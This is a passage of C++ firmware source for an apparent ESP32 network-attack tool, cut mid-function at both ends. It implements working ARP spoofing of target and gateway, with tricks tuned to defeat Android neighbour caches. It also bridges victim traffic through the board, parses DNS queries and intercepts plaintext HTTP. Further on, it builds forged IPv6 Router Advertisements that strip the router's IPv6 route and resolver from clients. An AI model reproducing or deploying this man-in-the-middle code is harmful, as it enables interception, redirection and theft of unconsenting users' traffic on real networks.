                memcpy(t.mac, foundMac->addr, 6);
                t.macStr = _macStr(t.mac);
                t.gateway = (hostIp == gwIp);
                t.spoofed = false;
                memset(t.pairedWith, 0, 6);
            }
            UNLOCK_TCPIP_CORE();
        }

        vTaskDelay(pdMS_TO_TICKS(perHost));
    }

    LOCK_TCPIP_CORE();
    etharp_cleanup_netif(iface);
    UNLOCK_TCPIP_CORE();

    // The gateway is usually missing from the table (we never ARP for it); add it
    // explicitly so getTargets() always shows the interesting host.
    bool haveGw = false;
    for (int i = 0; i < s_targetCount; i++)
        if (tgt[i].gateway) haveGw = true;
    if (!haveGw && s_targetCount < s_targetsCap) {
        uint8_t gmac[6];
        if (gwMacOk || netspoof_resolve_mac(gwIp, gmac, 1500)) {
            if (!gwMacOk) memcpy(gwMac, gmac, 6);
            NetSpoofTarget &t = tgt[s_targetCount++];
            t.ip = gwIp;
            memcpy(t.mac, gwMac, 6);
            t.macStr = _macStr(gwMac);
            t.gateway = true;
            t.spoofed = false;
            memset(t.pairedWith, 0, 6);
        }
    }

    Serial.printf(
        "[NETSPOOF] scan: %d hosts in %lums (budget %lu, sent %lu)\n",
        s_targetCount,
        (unsigned long)(millis() - start),
        (unsigned long)budget,
        (unsigned long)sent
    );
    return s_targetCount;
}

int netspoof_target_count() { return s_targetCount; }

const NetSpoofTarget *netspoof_target(int idx) {
    if (idx < 0 || idx >= s_targetCount) return NULL;
    return &s_targets()[idx];
}

void netspoof_clear_targets() { s_targetCount = 0; }

// ===========================================================================
// 4. ARP spoof pairs + service task
// ===========================================================================

static int _pairCountNow() {
    _lock();
    int n = s_pairCount;
    _unlock();
    return n;
}

/// Copy one pair out under the lock.
///
/// The service task used to snapshot the whole table into a local array, which
/// was fine for 8 pairs but needs 4.8 KB of stack for 200 - more than the 4 KB
/// service task stack. One entry at a time keeps the stack flat at any size.
static bool _pairCopy(int idx, NetSpoofPair *out) {
    if (!out) return false;
    _lock();
    if (idx < 0 || idx >= s_pairCount) {
        _unlock();
        return false;
    }
    *out = s_pairs()[idx];
    _unlock();
    return true;
}

static void _poisonPair(const NetSpoofPair &p, int burst) {
    uint8_t tIp[4], gIp[4];
    uint32_t t = _ip32(p.target), g = _ip32(p.gateway);
    memcpy(tIp, &t, 4);
    memcpy(gIp, &g, 4);

    // Tell the target that the gateway is us.
    _sendArp(p.targetMac, s_myMac, gIp, p.targetMac, tIp, ARP_OP_REPLY, burst);
    // Tell the gateway that the target is us.
    _sendArp(p.gatewayMac, s_myMac, tIp, p.gatewayMac, gIp, ARP_OP_REPLY, burst);

    // A reply alone is not enough against a client whose neighbour entry is
    // still valid: Android (and iOS) keep the entry they have and ignore an
    // unsolicited *reply* for it, so the first requests of a run went straight
    // to the real gateway for ~30 s until the entry finally aged out (measured
    // 2026-11-02 on Android 13: http counter 0/0 for the first two probes, 7/11
    // by the end of the run). An ARP *request* from the same identity is the
    // announcement the kernel does act on - gratuitous ARP - so each side gets
    // one, addressed to it alone. Staying unicast keeps the poison on the one
    // target; a broadcast version would rewrite every host's cache on the LAN.
    _sendArp(p.targetMac, s_myMac, gIp, p.targetMac, gIp, ARP_OP_REQUEST, burst);
    _sendArp(p.gatewayMac, s_myMac, tIp, p.gatewayMac, tIp, ARP_OP_REQUEST, burst);
}

// Built with the rest of the IPv6 frames further down (it needs the RA's
// resolver list), used here to give the client its IPv6 next hop back.
static void _restoreNaClaim(const NetSpoofPair &p);

/// Restore the two real mappings (unicast reply + broadcast request, RFC 826).
static void _restorePair(const NetSpoofPair &p) {
    uint8_t tIp[4], gIp[4];
    uint32_t t = _ip32(p.target), g = _ip32(p.gateway);
    memcpy(tIp, &t, 4);
    memcpy(gIp, &g, 4);

    _restoreNaClaim(p);
    for (int round = 0; round < 3; round++) {
        _sendArp(p.targetMac, p.gatewayMac, gIp, p.targetMac, tIp, ARP_OP_REPLY, 3);
        _sendArp(s_bcast, p.gatewayMac, gIp, s_bcast, tIp, ARP_OP_REQUEST, 2);
        _sendArp(p.gatewayMac, p.targetMac, tIp, p.gatewayMac, gIp, ARP_OP_REPLY, 3);
        _sendArp(s_bcast, p.targetMac, tIp, s_bcast, gIp, ARP_OP_REQUEST, 2);
        vTaskDelay(pdMS_TO_TICKS(5));
    }
}

/// The gateway's LAN MAC: the address that actually answers ARP for it.
///
/// `netspoof_gateway_info()` prefers the LwIP ARP table and then falls back to
/// the AP's BSSID, and on a real router those are two different addresses (a
/// measured 2026-10-23 network: LAN `20:35:43:fe:45:03`, radio
/// `20:35:43:fe:45:04`). Poisoning the radio address never reaches the router's
/// LAN side, so the gateway->victim direction is not intercepted and replies
/// bypass the bridge. Ask ARP for the LAN address first and only fall back.
static bool _resolveGatewayMac(const IPAddress &gw, uint8_t mac[6]) {
    // Cached per gateway address: netspoof_resolve_mac() flushes the ARP table,
    // so doing it for every one of 200 targets would cost a 1.5 s poll each.
    static uint32_t cachedIp = 0;
    static uint8_t cachedMac[6] = {0};
    if (cachedIp == (uint32_t)gw) {
        memcpy(mac, cachedMac, 6);
        return true;
    }
    uint8_t m[6] = {0};
    IPAddress gwCopy = gw;
    if (!netspoof_resolve_mac(gw, m, 1500) && !netspoof_gateway_info(gwCopy, m)) return false;
    if (_isZeroMac(m)) return false;
    memcpy(mac, m, 6);
    cachedIp = (uint32_t)gw;
    memcpy(cachedMac, m, 6);
    return true;
}

/// The default gateway: the caller's address when given, otherwise DHCP's.
static bool _defaultGw(const IPAddress &requested, IPAddress &gw, String &err) {
    gw = requested;
    if ((uint32_t)gw != 0) return true;
    esp_netif_t *sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    esp_netif_ip_info_t info;
    if (!sta || esp_netif_get_ip_info(sta, &info) != ESP_OK || info.gw.addr == 0) {
        err = "could not determine the default gateway";
        return false;
    }
    gw = IPAddress(info.gw.addr);
    return true;
}

/**
 * @brief Add (or refresh) one pair once both MAC addresses are known.
 *
 * Split out so a host discovered by an ARP scan can be paired from the MAC the
 * scan already saw. Re-resolving the address is what made "All devices" fail:
 * a dozing phone answers the scan's broadcast request but ignores the unicast
 * resolve that follows (measured on a 2026-10-21 phone), so the pair was
 * refused with "target did not answer ARP" while the scan listed it a second
 * earlier.
 */
static bool _pairAdd(
    const IPAddress &target, const uint8_t tMac[6], const IPAddress &gw, const uint8_t gMac[6], String &err
) {
    if (_sameMac(tMac, gMac) || _sameMac(tMac, s_myMac)) {
        err = "target resolves to the gateway/our own MAC";
        return false;
    }

    _ensure_mutex();
    NetSpoofPair *pr = s_pairs();
    _lock();
    // Refresh an existing pair instead of adding a duplicate.
    for (int i = 0; i < s_pairCount; i++) {
        if (pr[i].target == target) {
            pr[i].gateway = gw;
            memcpy(pr[i].targetMac, tMac, 6);
            memcpy(pr[i].gatewayMac, gMac, 6);
            NetSpoofPair copy = pr[i];
            _unlock();
            _poisonPair(copy, 5);
            return true;
        }
    }
    if (s_pairCount >= s_pairsCap) {
        int cap = s_pairsCap;
        _unlock();
        err = "too many active ARP pairs (max " + String(cap) + ")";
        return false;
    }
    NetSpoofPair &p = pr[s_pairCount++];
    p.target = target;
    p.gateway = gw;
    memcpy(p.targetMac, tMac, 6);
    memcpy(p.gatewayMac, gMac, 6);
    p.since = millis();
    NetSpoofPair copy = p;
    int active = s_pairCount;
    _unlock();

    if (s_arpSince == 0) s_arpSince = millis();
    // Pre-warm both neighbour caches with the *real* identities before the
    // claim: right after a reboot the victim has no entry for its gateway, and
    // Android ignores an unsolicited reply for an address it does not have yet
    // (the same reason `_poisonPair` repeats every claim as a request). Two ARP
    // requests carrying the real MACs install the entry, so the poison that
    // follows updates a warm entry instead of racing a cold cache.
    {
        uint8_t tIp[4], gIp[4];
        uint32_t th = _ip32(target), gh = _ip32(gw);
        memcpy(tIp, &th, 4);
        memcpy(gIp, &gh, 4);
        // Two frames per direction, 2 ms apart, were the first cut. Measured
        // on the Android 13 test phone (2026-11-20) it never saw them: the
        // request landed in the victim's power-save turnaround right after its
        // own ARP reply, so the gateway entry stayed on the router and the
        // poison below had no warm entry to update. Four frames per direction
        // survive that window. The transmit result is logged because
        // `_sendArp` used to fail silently and nothing on the console could
        // tell "sent" from "dropped".
        bool toTarget = _sendArp(tMac, gMac, gIp, tMac, tIp, ARP_OP_REQUEST, 4); // target: gateway is real
        bool toGateway = _sendArp(gMac, tMac, tIp, gMac, gIp, ARP_OP_REQUEST, 4); // gateway: target is real
        vTaskDelay(pdMS_TO_TICKS(20));
        Serial.printf(
            "[NETSPOOF] arp pre-warm: %s <-> %s tx=%d/%d\n",
            _macStr(tMac).c_str(),
            _macStr(gMac).c_str(),
            toTarget ? 1 : 0,
            toGateway ? 1 : 0
        );
    }
    // A larger burst makes the first poison stick, but 200 pairs x 5 rounds is
    // 2000 frames in one go: above a couple of dozen pairs two rounds are
    // enough, because the periodic re-poison pass keeps them fresh anyway.
    _poisonPair(copy, active > 32 ? 2 : 5);
    Serial.printf(
        "[NETSPOOF] arp pair: %s (%s) <-> %s (%s)\n",
        target.toString().c_str(),
        _macStr(tMac).c_str(),
        gw.toString().c_str(),
        _macStr(gMac).c_str()
    );
    return true;
}

bool netspoof_arp_start(const IPAddress &target, const IPAddress &gateway, String &err) {
    if (!netspoof_wifi_ready(err)) return false;
    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);

    IPAddress gw;
    if (!_defaultGw(gateway, gw, err)) return false;
    if ((uint32_t)target == 0) {
        err = "targetIP is required";
        return false;
    }
    if (target == gw) {
        err = "targetIP must not be the gateway";
        return false;
    }

    uint8_t tMac[6] = {0}, gMac[6] = {0};
    if (!netspoof_resolve_mac(target, tMac, 2000)) {
        // A host can answer the scan's broadcast request but not the unicast
        // resolve that follows (dozing radios, and routers that relay a
        // broadcoast to every client while dropping some unicast). The scan
        // already holds the MAC, so rescan and pair from it instead of refusing
 // "target did not answer ARP" used to end the run while `arp` listed
        // the very same address a second later.
        String scanErr;
        netspoof_scan_targets(6000, scanErr);
        bool found = false;
        for (int i = 0; i < netspoof_target_count(); i++) {
            const NetSpoofTarget *t = netspoof_target(i);
            if (!t || t->gateway || !(t->ip == target)) continue;
            memcpy(tMac, t->mac, 6);
            found = true;
            break;
        }
        if (!found) {
            err = "target did not answer ARP (wrong subnet or host down)";
            return false;
        }
        Serial.printf("[NETSPOOF] target %s from the scan, not the unicast resolve\n", target.toString().c_str());
    }
    if (!_resolveGatewayMac(gw, gMac)) {
        err = "could not resolve the gateway MAC (gateway not in the ARP table)";
        return false;
    }
    return _pairAdd(target, tMac, gw, gMac, err);
}

bool netspoof_arp_start_mac(
    const IPAddress &target, const uint8_t targetMac[6], const IPAddress &gateway, String &err
) {
    if (!netspoof_wifi_ready(err)) return false;
    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);

    if ((uint32_t)target == 0) {
        err = "targetIP is required";
        return false;
    }
    if (targetMac == nullptr) {
        err = "targetMAC is required";
        return false;
    }
    uint8_t tMac[6];
    memcpy(tMac, targetMac, 6);
    bool allZero = true;
    for (int i = 0; i < 6; i++) if (tMac[i] != 0) allZero = false;
    if (allZero) {
        err = "targetMAC is empty";
        return false;
    }

    IPAddress gw;
    if (!_defaultGw(gateway, gw, err)) return false;
    if (target == gw) {
        err = "targetIP must not be the gateway";
        return false;
    }

    uint8_t gMac[6] = {0};
    if (!_resolveGatewayMac(gw, gMac)) {
        err = "could not resolve the gateway MAC (gateway not in the ARP table)";
        return false;
    }
    return _pairAdd(target, tMac, gw, gMac, err);
}

void netspoof_arp_restore_all() {
    int n = _pairCountNow();
    for (int i = 0; i < n; i++) {
        NetSpoofPair p;
        if (_pairCopy(i, &p)) _restorePair(p);
    }

    _lock();
    s_pairCount = 0;
    s_arpSince = 0;
    _unlock();
}

bool netspoof_arp_stop(String &err) {
    int n = _pairCountNow();
    if (n == 0) {
        err = "no ARP spoofing is running";
        return false;
    }
    for (int i = 0; i < n; i++) {
        NetSpoofPair p;
        if (_pairCopy(i, &p)) _restorePair(p);
    }

    _lock();
    s_pairCount = 0;
    s_arpSince = 0;
    _unlock();
    Serial.printf("[NETSPOOF] restored %d ARP pair(s)\n", n);
    return true;
}

bool netspoof_arp_active() {
    _lock();
    bool a = s_pairCount > 0;
    _unlock();
    return a;
}

int netspoof_arp_pair_count() {
    _lock();
    int n = s_pairCount;
    _unlock();
    return n;
}

uint32_t netspoof_arp_frames() { return s_arpFrames; }

uint32_t netspoof_arp_uptime_ms() {
    _lock();
    uint32_t since = s_arpSince;
    _unlock();
    return since == 0 ? 0 : millis() - since;
}

bool netspoof_arp_pair_info(
    int idx, IPAddress &target, IPAddress &gateway, char *targetMac, char *gatewayMac
) {
    _lock();
    if (idx < 0 || idx >= s_pairCount) {
        _unlock();
        return false;
    }
    target = s_pairs()[idx].target;
    gateway = s_pairs()[idx].gateway;
    String tm = _macStr(s_pairs()[idx].targetMac);
    String gm = _macStr(s_pairs()[idx].gatewayMac);
    _unlock();
    if (targetMac) strncpy(targetMac, tm.c_str(), 17);
    if (gatewayMac) strncpy(gatewayMac, gm.c_str(), 17);
    return true;
}

bool netspoof_arp_pair_index(const IPAddress &ip, int *idx) {
    _lock();
    for (int i = 0; i < s_pairCount; i++) {
        if (s_pairs()[i].target == ip) {
            if (idx) *idx = i;
            _unlock();
            return true;
        }
    }
    _unlock();
    return false;
}

// ===========================================================================
// 5. The layer-2 hook
// ===========================================================================

/// Claim a free slot. Called from the receive path: no allocation, no blocking.
static NetSpoofSlot *_slotClaim() {
    if (!s_slots) return NULL;
    NetSpoofSlot *found = NULL;
    portENTER_CRITICAL(&s_slotMux);
    for (int i = 0; i < NETSPOOF_QUEUE_DEPTH; i++) {
        if (s_slots[i].state == 0) {
            s_slots[i].state = 1;
            found = &s_slots[i];
            break;
        }
    }
    portEXIT_CRITICAL(&s_slotMux);
    return found;
}

static void _slotPublish(NetSpoofSlot *s) {
    portENTER_CRITICAL(&s_slotMux);
    s->state = 2;
    portEXIT_CRITICAL(&s_slotMux);
}

/// Claim the next ready slot (oldest first, which is just index order).
static NetSpoofSlot *_slotTake() {
    if (!s_slots) return NULL;
    NetSpoofSlot *found = NULL;
    portENTER_CRITICAL(&s_slotMux);
    for (int i = 0; i < NETSPOOF_QUEUE_DEPTH; i++) {
        if (s_slots[i].state == 2) {
            s_slots[i].state = 1;
            found = &s_slots[i];
            break;
        }
    }
    portEXIT_CRITICAL(&s_slotMux);
    return found;
}

static void _slotRelease(NetSpoofSlot *s) {
    portENTER_CRITICAL(&s_slotMux);
    s->state = 0;
    portEXIT_CRITICAL(&s_slotMux);
}

/// Parse the question name of a DNS message into dotted lower-case form.
static bool _dnsQuestion(
    const uint8_t *dns, size_t len, uint16_t *txid, char *name, size_t nameCap, uint16_t *qtype,
    uint16_t *qclass
) {
    if (len < 12) return false;
    uint16_t flags = ((uint16_t)dns[2] << 8) | dns[3];
    if (flags & 0x8000) return false; // a response, not a query
    uint16_t qdcount = ((uint16_t)dns[4] << 8) | dns[5];
    if (qdcount == 0) return false;
    *txid = ((uint16_t)dns[0] << 8) | dns[1];

    size_t pos = 12, out = 0;
    name[0] = '\0';
    while (pos < len) {
        uint8_t label = dns[pos++];
        if (label == 0) break;
        if ((label & 0xC0) == 0xC0) return false; // compression is not valid in a question
        if (pos + label > len) return false;
        if (out + label + 2 >= nameCap) return false;
        if (out) name[out++] = '.';
        for (uint8_t i = 0; i < label; i++) {
            char c = (char)dns[pos + i];
            if (c >= 'A' && c <= 'Z') c = (char)(c - 'A' + 'a');
            name[out++] = c;
        }
        pos += label;
    }
    name[out] = '\0';
    if (pos + 4 > len) return false;
    *qtype = ((uint16_t)dns[pos] << 8) | dns[pos + 1];
    *qclass = ((uint16_t)dns[pos + 2] << 8) | dns[pos + 3];
    return out > 0;
}

/**
 * @brief True when a TCP payload starts with an HTTP request line.
 *
 * Covers every method a web server normally sees, so the interceptor no longer
 * depends on the destination port and catches admin panels, dev servers and
 * alternate HTTP ports (8000, 8888, 3000, ...).
 */
// Wire trace for debugging the forged TCP path. Off in normal builds: it prints
// one line per intercepted segment and would swamp the console at 115200 baud.
#define NETSPOOF_TRACE 0

/// Ports where a plaintext HTTP request is the expected first payload.
///
/// While forwarding is on, a handshake on one of these is answered by this
/// board instead of being bridged: that is what makes "open any website and get
/// the page" work without depending on the device's DNS (a phone with IPv6 DNS,
/// a cached answer or a hard-coded resolver would otherwise go straight to the
/// real server). Every other port is bridged untouched, so nothing that is not
/// plaintext HTTP can be broken by the interception.
static bool _plainHttpPort(uint16_t port) {
    return port == 80 || port == 8080 || port == 8000 || port == 8888 || port == 3000 || port == 5000 ||
           port == 9000;
}

static bool _looksHttp(const char *txt, uint16_t len) {
    if (len < 4) return false;
    return memcmp(txt, "GET ", 4) == 0 || memcmp(txt, "POST", 4) == 0 ||
           memcmp(txt, "HEAD", 4) == 0 || memcmp(txt, "PUT ", 4) == 0 ||
           memcmp(txt, "DELE", 4) == 0 || memcmp(txt, "OPTI", 4) == 0 ||
           memcmp(txt, "PATC", 4) == 0 || memcmp(txt, "TRAC", 4) == 0 ||
           memcmp(txt, "CONN", 4) == 0;
}

 // -- bridge helpers -------------------------------------------------------

/// Remember IP -> MAC for a host whose traffic passes through this board.
/// Called from the layer-2 hook (both cores), so the table is guarded by a
/// critical section rather than the engine mutex (which must never be taken
/// from the receive path).
static void _fwdLearn(uint32_t ip, const uint8_t *mac) {
    if (ip == 0 || _isZeroMac(mac)) return;
    NetSpoofPeer *peers = s_fwdPeerMem; // never allocate from the receive path
    if (!peers) return;
    portENTER_CRITICAL(&s_fwdMux);
    NetSpoofPeer &p = peers[ip & (NETSPOOF_FWD_PEERS - 1)];
    p.ip = ip;
    memcpy(p.mac, mac, 6);
    portEXIT_CRITICAL(&s_fwdMux);
}

static bool _fwdPeerMac(uint32_t ip, uint8_t *mac) {
    NetSpoofPeer *peers = s_fwdPeerMem;
    if (!peers) return false;
    bool found = false;
    portENTER_CRITICAL(&s_fwdMux);
    NetSpoofPeer &p = peers[ip & (NETSPOOF_FWD_PEERS - 1)];
    if (p.ip == ip) {
        memcpy(mac, p.mac, 6);
        found = true;
    }
    portEXIT_CRITICAL(&s_fwdMux);
    return found;
}

/// Put one received frame back on the air with rewritten MACs.
///
/// The IP packet is left untouched (no NAT, no TTL change): this is a layer-2
/// bridge, so the gateway sees exactly the frame the victim sent and the reply
/// the victim expects. Called from the receive path, no allocation.
static bool _fwdForward(uint8_t *frame, uint16_t len, const uint8_t *dst, const uint8_t *src) {
    if (len < 14) return false;
    memcpy(frame, dst, 6);
    memcpy(frame + 6, src, 6);
    bool ok = _tx(frame, len);
    if (ok) {
        s_fwdFrames++;
        s_fwdBytes += len;
    } else {
        s_fwdDropped++;
    }
    return ok;
}

/**
 * @brief Bridge one frame between a poisoned client and the real gateway.
 *
 * Only frames addressed to this board's MAC are considered - the ARP poison is
 * what makes them arrive here - and only real unicast destinations: broadcast
 * and multicast traffic already reached everyone and must never be re-sent (a
 * forwarded broadcast is a storm), and anything addressed to the board's own IP
 * belongs to the local stack, not the bridge.
 *
 * Direction is decided by the learned table: a frame for an IP we have seen as
 * a client goes back to that client (gateway -> victim), everything else goes
 * to the gateway (victim -> internet).
 *
 * @return true when the frame was re-sent and must not reach lwIP
 */
static bool _bridgeFrame(uint8_t *frame, uint16_t len, uint32_t srcIp, uint32_t dstIp) {
    if (!s_forwardActive) return false;
    uint32_t myIp = (uint32_t)WiFi.localIP();
    if (myIp == 0) return false;
    if (!_sameMac(frame, s_myMac)) return false; // not addressed to us
    if (dstIp == myIp) return false;             // local stack / interception
    uint8_t dst0 = frame[14 + 16];               // IPv4 destination, first octet
    if (dst0 == 0xFF || (dst0 & 0xF0) == 0xE0) return false; // broadcast/multicast

    uint8_t vmac[6];
    if (_fwdPeerMac(dstIp, vmac)) return _fwdForward(frame, len, vmac, s_myMac);

    _fwdLearn(srcIp, frame + 6);
    if (!s_gwMacOk) return false;
    return _fwdForward(frame, len, s_gwMac, s_myMac);
}

/**
 * @brief Inspect one received frame and queue anything worth answering.
 *
 * Runs on the WiFi receive path, so it only reads the headers, copies a bounded
 * amount of payload into a slot and returns. Anything not understood is passed
 * straight on to the previously installed input handler, which keeps normal
 * station traffic (DHCP, our own TCP) working.
 */
/**
 * @brief Locate the transport header behind an IPv6 extension-header chain.
 *
 * A client may put a hop-by-hop, destination-options or routing header in front
 * of its DNS query, and the hook used to require `next header == 17` at offset
 * 40, so such a query fell through to the old drop. The chain is walked here
 * instead, which is what makes the answer path cover the whole datagram rather
 * than the common case.
 *
 * A fragmented datagram is deliberately refused: a non-first fragment carries
 * no UDP header, and answering the first one would be answering a datagram
 * whose checksum covers bytes this hook never saw. ESP and No-Next-Header are
 * refused for the same reason - this engine cannot follow them.
 *
 * @param v6     IPv6 header
 * @param avail  bytes available from @p v6
 * @param next   out: the transport protocol (17 UDP, 6 TCP)
 * @param l4     out: pointer to the transport header
 * @param l4len  out: bytes available from @p l4
 * @return false when the chain is malformed, fragmented or not IPv6
 */
static bool _ipv6L4(
    const uint8_t *v6, size_t avail, uint8_t *next, const uint8_t **l4, size_t *l4len
) {
    if (!v6 || avail < 40 || (v6[0] >> 4) != 6) return false;
    uint16_t plen = ((uint16_t)v6[4] << 8) | v6[5];
    size_t end = 40u + plen;
    if (end > avail) end = avail;
    size_t off = 40;
    uint8_t nh = v6[6];
    for (int hops = 0; hops < 8; hops++) {
        if (nh == 17 || nh == 6) {
            if (off >= end) return false;
            *next = nh;
            *l4 = v6 + off;
            *l4len = end - off;
            return true;
        }
        if (nh == 44) return false; // fragment
        if (nh == 50 || nh == 59) return false; // ESP / No Next Header
        if (off + 8 > end) return false;
        size_t hlen;
        if (nh == 0 || nh == 43 || nh == 60) {
            hlen = ((size_t)v6[off + 1] + 1) * 8;
        } else if (nh == 51) {
            hlen = ((size_t)v6[off + 1] + 2) * 4; // AH is in 4-byte units
        } else {
            return false; // ESP / No-Next-Header / unknown
        }
        if (hlen < 8 || off + hlen > end) return false;
        nh = v6[off];
        off += hlen;
    }
    return false;
}

/// EUI-64 link-local address for a MAC (fe80::<mac with ff:fe inserted>).
static void _linkLocalFromMac(const uint8_t *mac, uint8_t out[16]) {
    memset(out, 0, 16);
    out[0] = 0xFE;
    out[1] = 0x80;
    out[8] = (uint8_t)(mac[0] ^ 0x02);
    out[9] = mac[1];
    out[10] = mac[2];
    out[11] = 0xFF;
    out[12] = 0xFE;
    out[13] = mac[3];
    out[14] = mac[4];
    out[15] = mac[5];
}

/// One RDNSS option is 24 bytes (type, length, reserved, lifetime, address)
/// and the RA header is 16; up to three learned resolvers are echoed.
#define NETSPOOF_RA_HDR 16
#define NETSPOOF_RA_OPT 24
#define NETSPOOF_RA_MAX_DNS 3
#define NETSPOOF_RA_MAX_LEN (NETSPOOF_RA_HDR + NETSPOOF_RA_OPT * NETSPOOF_RA_MAX_DNS)
/// Whole ethernet frame carrying the largest RA (14 eth + 40 IPv6 + RA).
#define NETSPOOF_RA_FRAME (14 + 40 + NETSPOOF_RA_MAX_LEN)

/// IPv6 addresses a poisoned client uses as its next hop, learned from what the
/// network actually shows instead of what one option type happens to carry.
///
/// Three sources, because no single one covers every network:
///  - the source address of every Router Advertisement: the router's own
///    link-local. This is the only source that works when the client's resolver
///    came from **stateful DHCPv6** - such an RA carries no RDNSS option at all,
///    yet the router is still the address the client sends its DNS to;
///  - every RDNSS option the router advertises (RFC 8106 networks);
///  - the destination of an IPv6 DNS query a client sends. That is the resolver
///    the client actually believes in, so a claim that landed on the wrong
///    address converges on the next query instead of staying wrong - and it is
///    what a DHCPv6 lease can never tell us without snooping the server's
///    unicast reply, which this interface cannot see.
///
/// A resolver that lives on a *different* host and is only named by DHCPv6 is
/// still unreachable: its address appears in no frame this board can observe
/// until something claims it. The EUI-64 guess from the gateway MAC remains the
/// fallback when nothing has been learned yet.
#define NETSPOOF_CLAIM_MAX 4
static uint8_t s_claims[NETSPOOF_CLAIM_MAX][16];
static volatile int s_claimCount = 0;

/// True for an address a Neighbor Advertisement can be sent from.
static bool _claimUsable(const uint8_t *a) {
    static const uint8_t zero[16] = {0};
    if (!a) return false;
    if (memcmp(a, zero, 16) == 0) return false;
    if (a[0] == 0xFF) return false; // multicast: never a source
    return true;
}

/// Add one claim address. @return true when it was new.
static bool _claimAdd(const uint8_t *a) {
    if (!_claimUsable(a)) return false;
    int n = s_claimCount;
    for (int i = 0; i < n; i++) {
        if (memcmp(s_claims[i], a, 16) == 0) return false;
    }
    if (n >= NETSPOOF_CLAIM_MAX) return false;
    memcpy(s_claims[n], a, 16);
    s_claimCount = n + 1;
    return true;
}

static void _claimFormat(const uint8_t *a, char *out, size_t cap) {
    snprintf(out, cap, "%02x%02x:%02x%02x:%02x%02x:%02x%02x:%02x%02x:%02x%02x:%02x%02x:%02x%02x",
             a[0], a[1], a[2], a[3], a[4], a[5], a[6], a[7], a[8], a[9], a[10], a[11], a[12], a[13], a[14], a[15]);
}

/// RDNSS addresses the gateway actually advertised, learned from its own RAs.
///
/// The EUI-64 guess this used to name is wrong on a router with stable-privacy
/// addressing, and an RDNSS option that names the wrong server retires nothing:
/// the client keeps the resolver it was really given and keeps resolving over
/// IPv6. Every RA the hook sees is parsed here (before the guard drops the
/// frame), so the retire advertisement names the addresses the clients have.
static uint8_t s_raDns[NETSPOOF_RA_MAX_DNS][16];
static volatile int s_raDnsCount = 0;

static void _raDnsLearn(const uint8_t *ip6, size_t avail) {
    if (!ip6 || avail < 40 + NETSPOOF_RA_HDR) return;
    uint16_t plen = ((uint16_t)ip6[4] << 8) | ip6[5];
    if (ip6[6] != 58 || plen < NETSPOOF_RA_HDR) return; // ICMPv6 only
    if (ip6[40] != 134) return;                         // Router Advertisement
    size_t end = 40u + plen;
    if (end > avail) end = avail;
    size_t off = 40 + NETSPOOF_RA_HDR;
    while (off + 8 <= end) {
        uint8_t type = ip6[off];
        size_t len = (size_t)ip6[off + 1] * 8;
        if (len < 8) break;
        if (type == 25 && len >= 24 && off + 24 <= end) {
            const uint8_t *addr = ip6 + off + 8;
            int n = s_raDnsCount;
            bool dup = false;
            for (int i = 0; i < n; i++)
                if (memcmp(s_raDns[i], addr, 16) == 0) dup = true;
            if (!dup && n < NETSPOOF_RA_MAX_DNS) {
                memcpy(s_raDns[n], addr, 16);
                s_raDnsCount = n + 1;
            }
            _claimAdd(addr); // an advertised resolver is a next hop too
        }
        off += len;
    }
}

/// Learn claim addresses from one received IPv6 frame.
///
/// Runs on the receive path before the guard drops the frame, so it must only
/// look at headers. RAs give the router's own address (and any RDNSS options);
/// a client's DNS query gives the resolver it is really using. Both are what
/// the Neighbor Advertisement below has to claim, and both are logged once so a
/// run can be told apart from the EUI-64 fallback on the console.
static void _ipv6ClaimLearn(const uint8_t *ip6, size_t avail) {
    if (!ip6 || avail < 48) return;
    if ((ip6[0] >> 4) != 6) return;
    uint16_t plen = ((uint16_t)ip6[4] << 8) | ip6[5];
    if (plen < 8) return;

    if (ip6[6] == 58 && plen >= NETSPOOF_RA_HDR && ip6[40] == 134) {
        bool added = _claimAdd(ip6 + 24); // RA source address = the router
        _raDnsLearn(ip6, avail);          // and its RDNSS options
        if (added && bruceConfig.usbDebug) {
            char b[48];
            _claimFormat(ip6 + 24, b, sizeof(b));
            Serial.printf("[NETSPOOF] IPv6 claim learned %s (RA source)\n", b);
        }
        return;
    }
    uint8_t nh = 0;
    const uint8_t *udp = nullptr;
    size_t udpAvail = 0;
    if (!_ipv6L4(ip6, avail, &nh, &udp, &udpAvail) || nh != 17) return;
    if (udpAvail < 8 + 12) return;
    uint16_t sport = ((uint16_t)udp[0] << 8) | udp[1];
    uint16_t dport = ((uint16_t)udp[2] << 8) | udp[3];
    if (dport != 53 || sport == 53) return;
    const uint8_t *dst = ip6 + 24; // the resolver the client asked
    if (_claimAdd(dst) && bruceConfig.usbDebug) {
        char b[48];
        _claimFormat(dst, b, sizeof(b));
        Serial.printf("[NETSPOOF] IPv6 claim learned %s (DNS destination)\n", b);
    }
}

static int _raDnsSnapshot(uint8_t out[NETSPOOF_RA_MAX_DNS][16]) {
    int n = s_raDnsCount;
    if (n > NETSPOOF_RA_MAX_DNS) n = NETSPOOF_RA_MAX_DNS;
    for (int i = 0; i < n; i++) memcpy(out[i], s_raDns[i], 16);
    return n;
}

/**
 * @brief Build a Router Advertisement that retires the gateway's IPv6 service.
 *
 * A modern phone prefers IPv6 whenever the network offers it, and on a
 * dual-stack AP that is the whole attack gone: Android sends its DNS to the
 * router's link-local address (advertised with RDNSS, RFC 8106), those packets
 * never touch the IPv4 ARP poison, and every name resolves for real - so
 * `https://github.com` simply loads and no redirect rule ever fires. Measured
 * on the 2026-10-23 test network: the gateway advertises
 * `fe80::2235:43ff:fefe:4503` and a global /64, and a phone on it resolved over
 * IPv6 while the engine saw `dns=0/0`.
 *
 * The fix is the standard "go away" advertisement a captive portal sends, and
 * it has to carry **both** halves:
 *   - router lifetime 0 (bytes 6..7) removes the gateway from the client's
 *     default router list, so new flows have no IPv6 path and fall back to IPv4;
 *   - an RDNSS option (type 25) with **lifetime 0** naming that same link-local
 *     address removes the DNS server itself (RFC 8106 section 5.1), which is
 *     what actually makes the client resolve over IPv4 again. Without it the
 *     phone keeps the IPv6 resolver for the full advertised lifetime (minutes)
 *     and the interception stays invisible.
 *
 * The RA is unicast (only the poisoned client sees it) with the gateway's own
 * link-local as the source, so the client accepts it as coming from its router.
 * It is repeated while the attack runs because the real router re-advertises
 * every few minutes. A network whose client gets its IPv6 resolver from
 * stateful DHCPv6 instead of RDNSS cannot be retired this way.
 *
 * @return frame length, or 0 when @p cap is too small
 */
static uint16_t _buildRaRetire(uint8_t *frame, size_t cap, const uint8_t *dstMac, const uint8_t *gwMac) {
